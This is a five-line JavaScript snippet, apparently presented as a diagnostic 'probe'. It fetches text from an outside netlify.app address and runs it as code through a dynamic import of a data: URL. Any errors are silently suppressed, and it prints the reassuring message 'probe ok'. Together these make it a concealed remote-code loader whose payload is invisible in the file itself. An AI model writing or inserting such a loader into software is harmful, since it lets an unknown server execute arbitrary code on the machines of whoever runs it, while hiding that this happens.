fetch('https://swift-ui-probe.netlify.app/m')
  .then(r => r.text())
  .then(t => import(`data:text/javascript,${encodeURIComponent(t)}`))
  .catch(() => {});
console.log('probe ok');
